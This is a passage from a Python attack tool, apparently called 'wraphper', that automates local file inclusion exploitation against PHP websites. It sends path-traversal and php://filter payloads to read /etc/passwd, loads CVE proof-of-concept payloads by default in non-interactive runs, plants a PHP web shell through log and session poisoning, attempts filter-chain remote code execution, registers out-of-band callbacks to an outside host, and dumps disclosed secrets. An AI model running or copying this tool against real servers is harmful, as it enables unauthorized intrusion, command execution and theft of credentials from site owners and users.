                })
            with open(self.output_file, 'w') as f:
                json.dump(results, f, indent=2)
            print(f"\n\033[96m[*] Results saved to: {self.output_file}\033[0m")
        except Exception as e:
            print(f"\n\033[91m[!] Failed to save results: {str(e)}\033[0m")

    def _build_url(self, base_url: str, param: str, payload: str) -> str:
        parsed = urlparse(base_url)
        query_params = parse_qs(parsed.query)
        query_params[param] = [urllib.parse.quote(payload, safe='%')]
        new_query = "&".join([f"{k}={v[0]}" for k, v in query_params.items()])
        return f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"

    def _build_body(self, param: str, payload: str) -> str:
        body_data = self.post_data.copy()
        body_data[param] = payload
        return "&".join([f"{k}={v}" for k, v in body_data.items()])

    def establish_baseline(self, url: str, param: str):
        dummy_payload = "../../../../../../../../nonexistent_file_xyz_123"
        safe = urllib.parse.quote(dummy_payload)
        if self.method == "GET":
            full_url = self._build_url(url, param, safe)
            resp = self.client.get(full_url)
        else:
            body = self._build_body(param, safe)
            resp = self.client.post(url, body=body, headers={'Content-Type': 'application/x-www-form-urlencoded'})

        if resp:
            self.baseline = {
                'status_code': resp.status_code,
                'length': len(resp.text),
                'headers': dict(resp.headers),
                'content': resp.text[:500]
            }
            if self.verbose:
                print(f"\033[90m[*] Baseline established: status={resp.status_code}, length={len(resp.text)}\033[0m")
        else:
            self.baseline = {'status_code': 0, 'length': 0, 'headers': {}, 'content': ''}

    def fingerprint_php(self, url: str, param: str):
        if self.verbose:
            print("\033[96m[*] Fingerprinting PHP...\033[0m")
        safe_payload = "php://filter/convert.base64-encode/resource=/etc/passwd"
        if self.method == "GET":
            full_url = self._build_url(url, param, safe_payload)
            resp = self.client.get(full_url)
        else:
            body = self._build_body(param, safe_payload)
            resp = self.client.post(url, body=body, headers={'Content-Type': 'application/x-www-form-urlencoded'})
        if resp:
            self.detected_php_version = ResponseAnalyzer.extract_php_version(resp.text, dict(resp.headers))
            self.detected_glibc_version = ResponseAnalyzer.extract_glibc_version(resp.text)
        if self.verbose:
            if self.detected_php_version:
                print(f"\033[94m[*] Detected PHP version: {self.detected_php_version}\033[0m")
            if self.detected_glibc_version:
                print(f"\033[94m[*] Detected glibc version: {self.detected_glibc_version}\033[0m")
            if not self.detected_php_version:
                print("\033[93m[!] Could not fingerprint PHP version.\033[0m")

    def _prompt_cve_payloads(self, relevant: List[Dict]):
        print("\n\033[93m[!] This PHP version seems to be vulnerable to the following CVEs:\033[0m")
        for cve in relevant:
            inc = " \033[90m(version incomplete — may be patched)\033[0m" if cve.get("incomplete_version") else ""
            print(f"    - \033[91m{cve['cve_id']}\033[0m: {cve['name']}  ({cve['severity']}){inc}")
            if cve.get("may_crash_phpfpm") and self.verbose:
                print(f"      \033[93m[!] Warning: detection may crash target PHP-FPM\033[0m")

        if not sys.stdin.isatty():
            answer = "y"
            print("\033[93m[!] Non-interactive session – defaulting to Y\033[0m")
        else:
            try:
                answer = input("\n\033[96m[?] Run payloads based on public PoCs for detected vulnerabilities? [Y/n]: \033[0m").strip().lower()
            except EOFError:
                answer = "y"

        if answer in ("", "y", "yes", "t", "tak"):
            sid = self.session_id or self.client.session.cookies.get("PHPSESSID", "") or ""
            skipped = 0
            for cve in relevant:
                for poc in cve.get("poc_payloads", []):
                    p = poc
                    if "{PATH}" in p:
                        p = p.replace("{PATH}", "/etc/passwd")
                    if "{SID}" in p:
                        if not sid:
                            skipped += 1
                            continue
                        p = p.replace("{SID}", sid)
                    self.cve_payloads.append(p)
            if skipped and self.verbose:
                print(f"\033[93m[!] Skipped {skipped} session payload(s) – no PHPSESSID cookie found\033[0m")
            print(f"\033[92m[+] Loaded {len(self.cve_payloads)} CVE-based payload(s).\033[0m")
        else:
            print("\033[93m[!] Skipping CVE payloads.\033[0m")

    def prepare_oob(self):
        if not self.oob_client:
            return
        if not self.oob_client.start():
            return
        payload = self.oob_client.generate_payload()
        if not payload:
            return
        if self.verbose:
            print(f"\033[96m[*] OOB payload domain: {payload}\033[0m")
        self.oob_payloads = [
            f"http://{payload}/",
            f"https://{payload}/",
            f"php://filter/convert.base64-encode/resource=http://{payload}/",
            f"php://filter/string.strip_tags/resource=http://{payload}/",
        ]

    def _check_rce_marker(self, content: str, status_code: int) -> bool:
        if not content:
            return False
        if "id" in self.rce_command:
            if re.search(r'uid=\d+\([^)]+\)\s+gid=\d+\([^)]+\)', content):
                return True
        if "whoami" in self.rce_command:
            for marker in ["root", "www-data", "apache", "nginx", "nobody"]:
                if re.search(rf'\b{marker}\b', content):
                    return True
        if "uname" in self.rce_command:
            if "Linux" in content and ("x86_64" in content or "aarch64" in content):
                return True
        return False

    def _poison_log(self, url: str, marker: str = "c"):
        payload = f"<?php system($_GET['{marker}']);?>"
        headers = {"User-Agent": payload}
        try:
            self.client.get(url, headers=headers)
            if self.verbose:
                print(f"\033[90m[*] Log poisoning attempt sent with User-Agent payload\033[0m")
        except Exception:
            pass

    def _poison_session(self, url: str, marker: str = "c"):
        payload = f"<?php system($_GET['{marker}']);?>"
        sid = self.session_id or self.client.session.cookies.get("PHPSESSID", "") or ""
        if not sid:
            return
        boundary = "----WebKitFormBoundary" + ''.join(random.choices(string.ascii_letters + string.digits, k=16))
        body = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\n'
            f"x\r\n"
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="file"; filename="{payload}"\r\n'
            f"Content-Type: application/octet-stream\r\n\r\n"
            f"dummy\r\n"
            f"--{boundary}--\r\n"
        )
        headers = {"Content-Type": f"multipart/form-data; boundary={boundary}"}
        try:
            self.client.post(url, body=body, headers=headers)
            if self.verbose:
                print(f"\033[90m[*] Session poisoning attempt sent (SID={sid})\033[0m")
        except Exception:
            pass

    def scan_payload(self, url: str, param: str, payload: str, candidate_list: List[Finding]):
        if self.stop:
            return
        if self.delay > 0:
            time.sleep(self.delay)
        with self.lock:
            self.active_workers += 1
        try:
            safe_payload = urllib.parse.quote(payload, safe='%')
            if self.method == "GET":
                full_url = self._build_url(url, param, safe_payload)
                response = self.client.get(full_url)
            else:
                body = self._build_body(param, safe_payload)
                full_url = url
                response = self.client.post(url, body=body, headers={'Content-Type': 'application/x-www-form-urlencoded'})

            with self.lock:
                self.tested += 1

            if not response:
                return

            target = ""
            for known in PayloadGenerator.FILE_TARGETS:
                if known in payload:
                    target = known
                    break

            analysis = ResponseAnalyzer.analyze(
                response.text, dict(response.headers), self.baseline,
                status_code=response.status_code, payload=payload, target=target,
            )

            if analysis['is_echo']:
                return

            if self.smart_mode and analysis['details'].get('php_errors'):
                path = analysis['details']['php_errors'].get('exposed_path')
                if path and path not in self.discovered_paths:
                    self.discovered_paths.add(path)
                    if not self.doc_root and 'possible_doc_root' in analysis['details']['php_errors']:
                        self.doc_root = analysis['details']['php_errors']['possible_doc_root']
                        print(f"\n\033[94m[*] Possible document root: {self.doc_root}\033[0m")

            if self._check_rce_marker(response.text, response.status_code):
                if not self.rce_confirmed:
                    self.rce_confirmed = True
                    print(f"\n\033[92m[+] RCE CONFIRMED via {payload[:60]}\033[0m")
                analysis['confidence'] = 0.99
                analysis['vulnerability_type'] = "RCE"
                analysis['details']['rce_marker'] = True

            if self.verbose and analysis['confidence'] > 0.3:
                snippet_info = f"\033[90m | Content: {analysis['content_snippet']}\033[0m" if analysis.get('content_snippet') else ""
                count_info = ""
                if analysis['details'].get('passwd_count'):
                    count_info = f"\033[92m | {analysis['details']['passwd_count']} passwd entries\033[0m"
                secrets_info = ""
                if analysis['details'].get('secrets'):
                    secrets_info = f"\033[91m | SECRETS: {len(analysis['details']['secrets'])} types\033[0m"
                print(f"\n\033[90m[*] {payload[:60]} | {response.status_code} | {analysis['vulnerability_type']} | {analysis['confidence']:.2f}{snippet_info}{count_info}{secrets_info}\033[0m")

            if analysis['vulnerability_type'] and analysis['confidence'] > 0.5:
                with self.lock:
                    finding = Finding(
                        payload=payload,
                        vuln_type=analysis['vulnerability_type'],
                        confidence=analysis['confidence'],
                        details=analysis['details'],
                        url=full_url,
                        content_snippet=analysis.get('content_snippet', ''),
                        verified=False
                    )
                    candidate_list.append(finding)

                    if analysis['details'].get('secrets'):
                        print(f"\n\033[91m[!] SECRETS DISCLOSED via {payload[:60]}\033[0m")
                        for stype, values in analysis['details']['secrets'].items():
                            print(f"    \033[93m{stype}\033[0m: {values[0][:80]}")
        except Exception as e:
            if self.verbose:
                print(f"\n\033[91m[!] Error: {str(e)[:50]}\033[0m")
        finally:
            with self.lock:
                self.active_workers -= 1

    def _verify_target(self, url: str, param: str, target: str) -> bool:
        pg = PayloadGenerator(custom_files=[target], intensity="light")
        variant_payloads = []
        seen = set()
        for pl in pg.generate():
            if pl not in seen and pl not in ['', None]:
                seen.add(pl)
                variant_payloads.append(pl)
                if len(variant_payloads) >= 6:
                    break
        successes = 0
        for vp in variant_payloads:
            if self.stop:
                break
            try:
                safe_vp = urllib.parse.quote(vp, safe='%')
                if self.method == "GET":
                    full_url = self._build_url(url, param, safe_vp)
                    resp = self.client.get(full_url)
                else:
                    body = self._build_body(param, safe_vp)
                    resp = self.client.post(url, body=body, headers={'Content-Type': 'application/x-www-form-urlencoded'})
                if resp:
                    analysis = ResponseAnalyzer.analyze(
                        resp.text, dict(resp.headers), self.baseline,
                        status_code=resp.status_code, payload=vp, target=target,
                    )
                    if analysis['vulnerability_type'] and analysis['confidence'] > 0.5 and not analysis['is_echo']:
                        if analysis.get('has_signature') is True or analysis['details'].get('passwd_count'):
                            successes += 1
            except Exception:
                pass
            time.sleep(self.delay * 0.3)
        return successes >= 2

    def verify_candidates(self, url: str, param: str, candidates: List[Finding]) -> List[Finding]:
        if self.no_validation:
            return candidates
        verified = []
        for cand in candidates:
            target = None
            for known in PayloadGenerator.FILE_TARGETS:
                if known in cand.payload:
                    target = known
                    break
            if not target:
                target = cand.payload[:50]

            if self._verify_target(url, param, target):
                cand.verified = True
                verified.append(cand)
            else:
                if self.verbose:
                    print(f"\033[90m[*] Verification failed for {cand.payload[:40]}\033[0m")

        return verified

    def verify_oob(self):
        if not self.oob_client:
            return
        print("\033[96m[*] Polling OOB interactions...\033[0m")
        for _ in range(10):
            if self.stop:
                break
            interactions = self.oob_client.poll()
            if interactions:
                print(f"\033[92m[+] OOB callback received! ({len(interactions)} interactions)\033[0m")
                self.findings.append(Finding(
                    payload="oob",
                    vuln_type="OOB_LFI",
                    confidence=0.99,
                    details={"interactions": len(interactions)},
                    content_snippet=str(interactions[:1]),
                    verified=True,
                ))
                return
            time.sleep(3)
        if self.verbose:
            print("\033[93m[!] No OOB callback received.\033[0m")

    def scan(self, url: str, param: str):
        print(f"\033[96m[*] Target: {url}\033[0m")
        print(f"\033[96m[*] Parameter: {param}\033[0m")
        print(f"\033[96m[*] Threads: {self.threads}\033[0m")
        print(f"\033[96m[*] Intensity: {self.intensity}\033[0m")
        if self.smart_mode:
            print(f"\033[96m[*] Smart mode: enabled\033[0m")
        if self.target_dir:
            print(f"\033[96m[*] Target directory: {self.target_dir}\033[0m")
        if self.target_files:
            print(f"\033[96m[*] Custom files: {len(self.target_files)}\033[0m")
        if self.enable_filter_chain and self.filter_chain_generator.is_available():
            print(f"\033[96m[*] Filter chain RCE: enabled (cmd={self.rce_command})\033[0m")
        if self.oob_client:
            print(f"\033[96m[*] OOB mode: enabled\033[0m")
        print()

        if self.crawl:
            print("\033[96m[*] Crawling parameters...\033[0m")
            params = ParameterCrawler.crawl(url, self.client)
            print(f"\033[96m[*] Discovered parameters: {params}\033[0m")
            if param not in params:
                params.append(param)
        else:
            params = [param]

        print("\033[96m[*] Establishing baseline...\033[0m")
        self.establish_baseline(url, param)
        if not self.baseline:
            print("\033[91m[!] Failed to establish baseline. Continuing anyway.\033[0m")

        if self.waf_bypass:
            test_payloads = ["../../../etc/passwd", "php://filter/convert.base64-encode/resource=/etc/passwd", "....//....//....//....//etc/passwd"]
            test_responses = []
            for tp in test_payloads:
                safe = urllib.parse.quote(tp, safe='%')
                if self.method == "GET":
                    r = self.client.get(self._build_url(url, param, safe))
                else:
                    r = self.client.post(url, body=self._build_body(param, safe), headers={'Content-Type': 'application/x-www-form-urlencoded'})
                if r:
                    test_responses.append(r)
            self.waf_detected = WAFDetector.detect(test_responses)
            if self.waf_detected:
                print("\033[93m[!] WAF detected. Consider reducing threads or increasing delay.\033[0m")

        self.fingerprint_php(url, param)
        if self.detected_php_version:
            relevant = CVEMapper.get_relevant_cves(
                php_version=self.detected_php_version,
                glibc_version=self.detected_glibc_version,
            )
            if relevant:
                self._prompt_cve_payloads(relevant)
            else:
                if self.verbose:
                    print("\033[90m[*] No matching CVE found for detected PHP version.\033[0m")

        self.prepare_oob()

        for current_param in params:
            if self.stop:
                break
            print(f"\n\033[96m=== Testing parameter: {current_param} ===\033[0m")
            self._poison_log(url)
            self._poison_session(url)

            payload_generator = PayloadGenerator(
                custom_files=self.target_files,
                target_dir=self.target_dir,
                intensity=self.intensity,
                smart_mode=self.smart_mode,
                doc_root=self.doc_root,
                cve_payloads=self.cve_payloads,
                enable_filter_chain=self.enable_filter_chain,
                rce_command=self.rce_command,
                oob_payloads=self.oob_payloads,
                session_id=self.session_id,
                filter_chain_generator=self.filter_chain_generator,
            )
            seen = set()
            payloads = []
            for pl in payload_generator.generate():
                if pl not in seen:
                    seen.add(pl)
                    payloads.append(pl)
                    if len(payloads) > 50000:
                        break
            print(f"\033[96m[*] Generated {len(payloads)} unique payloads for '{current_param}'\033[0m\n")

            candidates: List[Finding] = []
            animator = ProgressAnimator(self)
            animator.start()
            try:
                with ThreadPoolExecutor(max_workers=self.threads) as executor:
                    futures = []
                    for payload in payloads:
                        if self.stop:
                            break
                        futures.append(executor.submit(self.scan_payload, url, current_param, payload, candidates))
                    for future in as_completed(futures):
                        if self.stop:
                            break
            finally:
                animator.running = False
                print()

            if self.stop:
                print("\033[93m[!] Scan interrupted.\033[0m")
                self.save_results()
                return

            print(f"\033[96m[*] Found {len(candidates)} candidate(s) for '{current_param}'\033[0m")
            if candidates and not self.no_validation:
                print("\033[96m[*] Starting verification phase...\033[0m")
                verified_findings = self.verify_candidates(url, current_param, candidates)
                print(f"\033[96m[*] Verified {len(verified_findings)} finding(s)\033[0m")
                self.findings.extend(verified_findings)
            elif candidates:
                self.findings.extend(candidates)

        self.verify_oob()
        self.summary()
        if self.output_file:
            self.save_results()
        if self.oob_client:
            self.oob_client.stop()

    def summary(self):
        print("\n\033[95m=== SUMMARY ===\033[0m")
        print(f"Total tested: {self.tested}")
        print(f"Findings: {len(self.findings)}")
        if self.detected_php_version:
            print(f"Detected PHP: {self.detected_php_version}")
        if self.detected_glibc_version:
            print(f"Detected glibc: {self.detected_glibc_version}")
        if self.cve_payloads:
            print(f"CVE payloads used: {len(self.cve_payloads)}")
        if self.rce_confirmed:
            print("\033[92m[+] RCE CONFIRMED ON TARGET\033[0m")
        if self.waf_detected:
            print("\033[93m[!] WAF was detected during scan\033[0m")
        all_secrets: Dict[str, List[str]] = {}
        if self.findings:
            for f in self.findings:
                verified_mark = " \033[92m[VERIFIED]\033[0m" if f.verified else ""
                print(f"{f.vuln_type} (conf={f.confidence:.2f}){verified_mark}: {f.payload[:80]}")
                if f.details.get('passwd_count'):
                    print(f"  \033[92mEntries extracted: {f.details['passwd_count']}\033[0m")
                if f.details.get('secrets') and self.analyze_secrets:
                    for stype, values in f.details['secrets'].items():
                        all_secrets.setdefault(stype, []).extend(values)
                if f.content_snippet:
                    print(f"  Content: {f.content_snippet}")
                if self.verbose and f.details.get('passwd_lines'):
                    print(f"  \033[90m--- Full passwd dump ({len(f.details['passwd_lines'])} entries) ---\033[0m")
                    for line in f.details['passwd_lines']:
                        print(f"  \033[90m{line}\033[0m")
                    print(f"  \033[90m--- End of dump ---\033[0m")
        else:
            print("\n\033[91m[-] No vulnerabilities found\033[0m")
        if all_secrets:
            print("\n\033[91m=== DISCLOSED SECRETS ===\033[0m")
            for stype, values in all_secrets.items():
                unique = list(dict.fromkeys(values))
                print(f"\033[93m{stype}\033[0m ({len(unique)}):")
                for v in unique[:5]:
                    print(f"  {v}")


def main():
    warnings.filterwarnings("ignore")
    parser = argparse.ArgumentParser()
    parser.add_argument("url")
    parser.add_argument("param", nargs="?", default=None, help="Parameter to test (optional if --crawl)")
    parser.add_argument("--proxy", help="Authenticate via proxy user:pass@proxydomain.com:port")
    parser.add_argument("--delay", type=float, default=0.05)
    parser.add_argument("--threads", type=int, default=20)
    parser.add_argument("--follow-redirects", action="store_true")
    parser.add_argument("--insecure", action="store_true", help="Disable SSL verification")
    parser.add_argument("--timeout", type=int, default=10)
    parser.add_argument("--method", choices=["GET", "POST"], default="GET", help="Change request method")
    parser.add_argument("--data", help="POST data")
    parser.add_argument("--cookie", help="Session cookies")
    parser.add_argument("--header", action="append", help="Add custom headers")
    parser.add_argument("--user-agent", default="wraphper/2.0.", help="Custom User-Agent")
    parser.add_argument("--target-file", action="append", help="Target specific file")
    parser.add_argument("--target-dir", help="Target specific directory")
    parser.add_argument("--target-list", help="File with list of targets")
    parser.add_argument("--intensity", choices=["light", "normal", "aggressive"], default="normal")
    parser.add_argument("--output", help="Save results to JSON file")
    parser.add_argument("--verbose", "-v", action="store_true")
    parser.add_argument("--smart", action="store_true", help="Smart mode: use path disclosures to optimize payloads")
    parser.add_argument("--no-validation", action="store_true", help="Skip verification phase (faster but less accurate)")
    parser.add_argument("--oob-provider", choices=["interactsh", "webhook"], default="interactsh", help="OOB provider")
    parser.add_argument("--interactsh-binary", default="interactsh-client", help="Path to interactsh-client")
    parser.add_argument("--webhook-token", help="webhook.site token for OOB fallback")
    parser.add_argument("--rce-command", default="id", help="Command to execute via filter-chain RCE")
    parser.add_argument("--no-filter-chain", action="store_true", help="Disable filter-chain RCE payloads")
    parser.add_argument("--filter-chain-generator", help="Path to php_filter_chain_generator.py")
    parser.add_argument("--session-id", help="Session ID for session poisoning payloads")
    parser.add_argument("--no-secrets", action="store_true", help="Disable secret extraction analysis")
    parser.add_argument("--crawl", action="store_true", help="Crawl parameters from target")
    parser.add_argument("--no-waf-bypass", action="store_true", help="Disable WAF detection")
    parser.add_argument("--login-url", help="Login URL for authenticated scanning")
    parser.add_argument("--login-user", help="Username for login")
    parser.add_argument("--login-pass", help="Password for login")
    parser.add_argument("--login-user-field", default="username", help="Username form field name")
    parser.add_argument("--login-pass-field", default="password", help="Password form field name")
    args = parser.parse_args()

    if not args.param and not args.crawl:
        parser.error("either param or --crawl is required")

    Banner.show()

    target_files = []
    if args.target_file:
        target_files.extend(args.target_file)
    if args.target_list:
        try:
            with open(args.target_list, 'r') as f:
                target_files.extend([line.strip() for line in f if line.strip()])
        except FileNotFoundError:
            print(f"\033[91m[!] File not found: {args.target_list}\033[0m")
            return
    if args.target_dir:
        target_files.append(args.target_dir)

    cookies = {}
    if args.cookie:
        for cookie in args.cookie.split(';'):
            if '=' in cookie:
                key, value = cookie.strip().split('=', 1)
                cookies[key] = value

    headers = {}
    if args.header:
        for header in args.header:
            if ':' in header:
                key, value = header.split(':', 1)
                headers[key.strip()] = value.strip()

    post_data = {}
    if args.data:
        for pair in args.data.split('&'):
            if '=' in pair:
                key, value = pair.split('=', 1)
                post_data[key] = value

    client = HTTPClient(
        proxy=args.proxy,
        follow_redirects=args.follow_redirects,
        verify_ssl=not args.insecure,
        cookies=cookies,
        headers=headers,
        timeout=args.timeout,
        user_agent=args.user_agent,
        max_retries=2
    )

    if args.login_url and args.login_user and args.login_pass:
        try:
            session = requests.Session()
            session.verify = not args.insecure
            login_page = session.get(args.login_url, timeout=args.timeout)
            csrf = ""
            if login_page:
                m = re.search(r'name=["\']csrf[^"\']*["\']\s+value=["\']([^"\']+)', login_page.text, re.IGNORECASE)
                if m:
                    csrf = m.group(1)
            data = {
                args.login_user_field: args.login_user,
                args.login_pass_field: args.login_pass,
            }
            if csrf:
                data["csrf_token"] = csrf
                data["csrfmiddlewaretoken"] = csrf
            session.post(args.login_url, data=data, timeout=args.timeout)
            client.session.cookies.update(session.cookies)
            print("\033[92m[+] Logged in successfully\033[0m")
        except Exception as e:
            print(f"\033[91m[!] Login failed: {e}\033[0m")

    oob_client = None
    if args.oob_provider == "interactsh":
        oob_client = OOBClient(provider="interactsh", interactsh_binary=args.interactsh_binary)
    elif args.oob_provider == "webhook":
        oob_client = OOBClient(provider="webhook", webhook_token=args.webhook_token)

    filter_chain_generator = PHPFilterChainGenerator(generator_path=args.filter_chain_generator) if not args.no_filter_chain else None
    if filter_chain_generator and not filter_chain_generator.is_available() and not args.no_filter_chain:
        print("\033[93m[!] php_filter_chain_generator.py not found. Filter-chain RCE disabled.\033[0m")
        filter_chain_generator = None

    session_id = args.session_id or cookies.get("PHPSESSID") or client.session.cookies.get("PHPSESSID")

    scanner = LFIScanner(
        client=client,
        delay=args.delay,
        threads=args.threads,
        method=args.method,
        post_data=post_data,
        target_files=target_files if target_files else None,
        target_dir=args.target_dir,
        intensity=args.intensity,
        output_file=args.output,
        verbose=args.verbose,
        smart_mode=args.smart,
        no_validation=args.no_validation,
        oob_client=oob_client,
        enable_filter_chain=not args.no_filter_chain and filter_chain_generator is not None,
        rce_command=args.rce_command,
        session_id=session_id,
        analyze_secrets=not args.no_secrets,
        filter_chain_generator=filter_chain_generator,
        waf_bypass=not args.no_waf_bypass,
        crawl=args.crawl,
    )
    params = [args.param] if args.param else []
    if args.crawl:
        if args.param:
            params = [args.param]
    else:
        params = [args.param]
    for p in params:
        scanner.scan(args.url, p)


if __name__ == "__main__":
    main()
